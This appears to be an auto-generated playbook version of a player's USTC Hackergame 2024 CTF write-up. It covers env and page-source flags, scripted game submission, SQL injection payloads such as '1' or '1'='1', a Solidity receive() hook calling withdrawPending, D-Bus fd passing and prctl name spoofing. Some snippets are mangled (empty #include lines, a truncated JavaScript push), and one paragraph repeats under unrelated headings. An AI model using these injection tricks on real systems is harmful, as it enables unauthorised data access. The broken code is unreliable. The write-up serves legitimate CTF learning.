# Purofle's Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FB955700F2791B5C`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/purofle/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/purofle/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

打开 USTC 校内 CTF 站内招新主页之后发现好熟悉的页面，这不就是 LiveTerm（ 好巧，我的主页也是基于 LiveTerm 的：archlinux.tech。 使用 help 查看所有可用的指令，在乱尝试几次后，发现 env 会输出第一个 flag。 第二个 flag 直接使用了 F12 大法，在 _next/static/chunks/pages/index-5cb01f7ec808f452.js 中搜索 flag 得到以下内容： 发现 flag 在 .flag 文件中，于是直接 cat .flag 得到第二个 flag。

## Concept

打开 USTC 校内 CTF 站内招新主页之后发现好熟悉的页面，这不就是 LiveTerm（ 好巧，我的主页也是基于 LiveTerm 的：archlinux.tech。 使用 help 查看所有可用的指令，在乱尝试几次后，发现 env 会输出第一个 flag。 第二个 flag 直接使用了 F12 大法，在 _next/static/chunks/pages/index-5cb01f7ec808f452.js 中搜索 flag 得到以下内容： 发现 flag 在 .flag 文件中，于是直接 cat .flag 得到第二个 flag。

## Objective

Reproduce the documented solution for Purofle's Writeup and recover the flag.

## Prerequisites

- 1. you must come from USTC; 2. you must be interested in security!

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 喜欢做签到的 CTFer 你们好呀
- 喜欢做签到的 CTFer 你们好呀 (command 2)
- 比大小王
- PaoluGPT

## Tools

python, file

## Phases

### analysis: 喜欢做签到的 CTFer 你们好呀

打开 USTC 校内 CTF 站内招新主页之后发现好熟悉的页面，这不就是 LiveTerm（ 好巧，我的主页也是基于 LiveTerm 的：archlinux.tech。 使用 help 查看所有可用的指令，在乱尝试几次后，发现 env 会输出第一个 flag。 第二个 flag 直接使用了 F12 大法，在 _next/static/chunks/pages/index-5cb01f7ec808f452.js 中搜索 flag 得到以下内容： 发现 flag 在 .flag 文件中，于是直接 cat .flag 得到第二个 flag。

```bash
ctfer@ustc-nebula:$ ~
env
PWD=<REDACTED_SECRET>
ARCH=loong-arch
NAME=Nebula-Dedicated-High-Performance-Workstation
OS=NixOS❄️
FLAG=<REDACTED_FLAG>
REQUIREMENTS=1. you must come from USTC; 2. you must be interested in security!
```

### analysis: 喜欢做签到的 CTFer 你们好呀 (command 2)

打开 USTC 校内 CTF 站内招新主页之后发现好熟悉的页面，这不就是 LiveTerm（ 好巧，我的主页也是基于 LiveTerm 的：archlinux.tech。 使用 help 查看所有可用的指令，在乱尝试几次后，发现 env 会输出第一个 flag。 第二个 flag 直接使用了 F12 大法，在 _next/static/chunks/pages/index-5cb01f7ec808f452.js 中搜索 flag 得到以下内容： 发现 flag 在 .flag 文件中，于是直接 cat .flag 得到第二个 flag。

```javascript
return t.("return", ".flag\noh-you-found-it\nAwards\nMembers\come-to-USTC-Nebula-sHomepage\nand-We-are-Waiting-or-U/");
```

### analysis: 比大小王

打开题目后先人工尝试，发现不可解（或许机器人可以（x）），F12 后发现其实就是发请求给 /game 拿到游戏数据后通过 submit 函数提交，于是写 JavaScript 脚本模拟提交，得到 flag。 注意 setTimeout 的时间不可少，不然会提示「检测到时空穿越，挑战失败！」。

```javascript
fetch('/game', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({}),
      })
        .then(response => response.json())
        .then(data => {
            answer = []
            data.values.forEach(v => {
                if (v[0] > v[1]) {
                    answer.push(">")
                } else {
                    answer.push(" {
                submit(answer)
            }, 5000);
        })
```

### analysis: PaoluGPT

下载题目源代码，查看 main.py 后，发现明显 SQL 注入点： 问题是我并不会 SQL 注入（x），所以直接搜索 SQL 注入的 payload（没错我的 SQL 注入是现场在维基百科学的），找到了 1' or '1'='1，于是直接尝试，构建出以下 conversation_id：

```python
results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
```

### analysis: PaoluGPT (command 2)

下载题目源代码，查看 main.py 后，发现明显 SQL 注入点： 问题是我并不会 SQL 注入（x），所以直接搜索 SQL 注入的 payload（没错我的 SQL 注入是现场在维基百科学的），找到了 1' or '1'='1，于是直接尝试，构建出以下 conversation_id：

Documented artifact:
1' or '1'='1' AND contents like '%flag%

### analysis: PaoluGPT (command 3)

下载题目源代码，查看 main.py 后，发现明显 SQL 注入点： 问题是我并不会 SQL 注入（x），所以直接搜索 SQL 注入的 payload（没错我的 SQL 注入是现场在维基百科学的），找到了 1' or '1'='1，于是直接尝试，构建出以下 conversation_id：

Documented artifact:
1' or '1'='1' AND contents NOT like '%<REDACTED_FLAG>' AND contents like '%flag%

### analysis: 转账又失败

第二题直接 revert 不行了，于是想想别的招（ [!NOTE] 我是真的抱着试一试的心态写出来的这一坨，没想到直接拿到 flag2 了 在 BatchTransfer 中发现了没用到的函数 withdrawPending，诶...这个函数是啥呢？要不...在 receive 里面调用一下这个函数试试？ 然后直接编译 Hakc 合约，拿到 flag2。

Documented artifact:
contract Hakc {
    BatchTransfer public batchTransfer;

    receive() external payable {
        batchTransfer = BatchTransfer(msg.sender);
        batchTransfer.withdrawPending();
    }
}

### analysis: What DBus Gonna Do?

flag1 查看源码后，发现调用 cn.edu.ustc.lug.hack.FlagService 的 getFlag1 函数并且带上 string 类型的 "Please give me flag1" 作为参数即可拿到 flag1： [!NOTE] 开始时候忘记 --system 了，导致一直报错，后来才知道这是系统总线

```bash
#!/bin/bash

dbus-send --system \
          --dest=cn.edu.ustc.lug.hack.FlagService \
          --type=method_call \
          --print-reply \
          /cn/edu/ustc/lug/hack/FlagService \
          cn.edu.ustc.lug.hack.FlagService.GetFlag1 \
          string:"Please give me flag1"
```

### analysis: If I Could Be A File Descriptor

观察 flagserver.c 发现 GetFlag2 的参数有以下要求： 需要一个文件描述符 需要一个 gint32 类型的参数作为 fd_index fd 不能指向系统上的文件 fd 必须可被读取 fd 读取到的内容必须是 Please give me flag2\n 经过整理之后，我们可以写出以下 C 代码： 这里我使用 pipe 创建了一个管道，然后将 Please give me flag2\n 写入管道，最后将管道的文件描述符传递给 D-Bus，成功拿到 flag2。

```c
#include "gio/gunixfdlist.h"
#include "glib.h"
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define DEST "cn.edu.ustc.lug.hack.FlagService"
#define OBJECT_PATH "/cn/edu/ustc/lug/hack/FlagService"
#define METHOD "GetFlag2"
#define INTERFACE "cn.edu.ustc.lug.hack.FlagService"

int main() {
  GError *error = NULL;
  GDBusConnection *connection;
  GVariant *result;

  connection = g_bus_get_sync(G_BUS_TYPE_SYSTEM, NULL, &error);
  if (!connection) {
    g_printerr("Failed to connect to the system bus: %s\n", error->message);
    g_error_free(error);
    return EXIT_FAILURE;
  }

  GUnixFDList *fd_list = g_unix_fd_list_new();
  int fd[2];
  if (pipe(fd) == -1) {
    perror("pipe");
    exit(EXIT_FAILURE);
  }

  const char *message = "Please give me flag2\n";
  write(fd[1], message, strlen(message));

  g_unix_fd_list_append(fd_list, fd[0], NULL);

  // Call the D-Bus method
  result = g_dbus_connection_call_with_unix_fd_list_sync(
      connection,
      DEST,                         // destination
      OBJECT_PATH,                  // object path
      INTERFACE,                    // interface name
      METHOD,                       // method
      g_variant_new("(h)", 0), // parameters
      NULL,                         // expected return type
      G_DBUS_CALL_FLAGS_NONE,
      -1,      // timeout (use default)
      fd_list, // Unix FD list
      NULL, NULL, &error);

  if (result) {
    gchar *flag;
    g_variant_get(result, "(s)", &flag);
    g_print("%s\n", flag);
    g_variant_unref(result);
  } else {
    g_printerr("Error calling D-Bus method %s: %s\n", METHOD, error->message);
    g_error_free(error);
  }

  g_object_unref(connection);

  return EXIT_SUCCESS;
}
```

### analysis: Comm Say Maybe

第三个 flag 给了 getflag3.c，但是它不会输出结果： 我们可以通过修改 getflag3.c 来输出结果： 经过编译上传后，依旧无法获取 flag3。查看 flagserver.c 发现会使用 /proc/%d/comm 检测调用者的名字是否是 flag3，直接使用 prctl 给进程设置名字即可： 编译上传后，成功拿到 flag3。

```c
if (result) {
  g_print("Get result but I won't show you :)\n");
  g_variant_unref(result);
}
```

### analysis: Comm Say Maybe (command 2)

第三个 flag 给了 getflag3.c，但是它不会输出结果： 我们可以通过修改 getflag3.c 来输出结果： 经过编译上传后，依旧无法获取 flag3。查看 flagserver.c 发现会使用 /proc/%d/comm 检测调用者的名字是否是 flag3，直接使用 prctl 给进程设置名字即可： 编译上传后，成功拿到 flag3。

```c
if (result) {
    // g_print("Get result but I won't show you :)\n");
    // print result
    gchar *flag;
    g_variant_get(result, "(s)", &flag);
    g_print("%s\n", flag);
    g_variant_unref(result);
}
```

### analysis: Comm Say Maybe (command 3)

第三个 flag 给了 getflag3.c，但是它不会输出结果： 我们可以通过修改 getflag3.c 来输出结果： 经过编译上传后，依旧无法获取 flag3。查看 flagserver.c 发现会使用 /proc/%d/comm 检测调用者的名字是否是 flag3，直接使用 prctl 给进程设置名字即可： 编译上传后，成功拿到 flag3。

```c
#include 
#include 

prctl(PR_SET_NAME, "getflag3");
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/purofle/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/purofle/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
